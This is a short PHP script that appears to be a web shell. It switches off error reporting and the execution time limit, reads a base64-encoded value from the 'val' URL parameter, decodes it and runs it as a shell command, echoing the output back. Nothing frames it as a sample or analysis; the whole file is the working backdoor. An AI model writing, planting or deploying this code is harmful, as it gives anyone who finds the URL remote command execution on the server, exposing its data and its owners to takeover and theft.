<?php
set_time_limit(0);
error_reporting(0);
$value = $_GET["val"];
echo shell_exec(base64_decode($value));
?>